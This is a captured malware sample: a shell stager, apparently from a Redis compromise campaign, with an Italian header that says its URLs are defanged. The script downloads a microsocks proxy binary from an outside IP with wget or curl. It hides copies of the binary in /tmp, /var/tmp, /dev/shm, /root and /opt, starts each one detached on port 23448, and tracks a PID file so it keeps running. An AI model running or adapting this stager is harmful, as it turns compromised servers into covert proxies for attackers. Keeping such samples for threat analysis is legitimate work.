#!/bin/sh
# ==============================================================================
# 14_Redis_Microsocks_Proxy — Ondata 4 Stager Dinamico (/d?p=23448)
# SHA-256: 64a1e3e32d2370e8bbe428dd13cd5b114bc183a3456c67b5ce87b3b9515e5c0e
# Cattura: 2026-12-07T18:51:20.594Z (1,006 byte)
# NOTA: URL defangati a scopo di sola documentazione statica.
# ==============================================================================

export no_proxy='*' NO_PROXY='*'
M=/tmp/.a4m2.23448.pid
if [ -f $M ] && kill -0 $(cat $M) 2>/dev/null; then exit 0; fi
pkill -f '[.]a4m -p 23448' >/dev/null 2>&1
F=/tmp/.a4m2
wget -qO $F hxxp://54.86.87[.]30:8899/microsocks 2>/dev/null || curl --noproxy '*' -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks 2>/dev/null
SZ=$(wc -c < $F 2>/dev/null || echo 0)
if [ "$SZ" -lt 30000 ]; then
  F=/var/tmp/.a4m2
  wget -qO $F hxxp://54.86.87[.]30:8899/microsocks 2>/dev/null || curl --noproxy '*' -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks 2>/dev/null
fi
chmod +x $F 2>/dev/null
for P in /tmp /var/tmp /dev/shm /root /opt; do
  cp $F $P/.a4m2 2>/dev/null
  chmod +x $P/.a4m2 2>/dev/null
  if command -v setsid >/dev/null 2>&1; then
    setsid $P/.a4m2 -p 23448 >/dev/null 2>&1 &
  elif command -v nohup >/dev/null 2>&1; then
    nohup $P/.a4m2 -p 23448 >/dev/null 2>&1 &
  else
    ( $P/.a4m2 -p 23448 >/dev/null 2>&1 & )
  fi
  PID=$!
  sleep 0.4
  if kill -0 $PID 2>/dev/null; then echo $PID > $M; fi
done
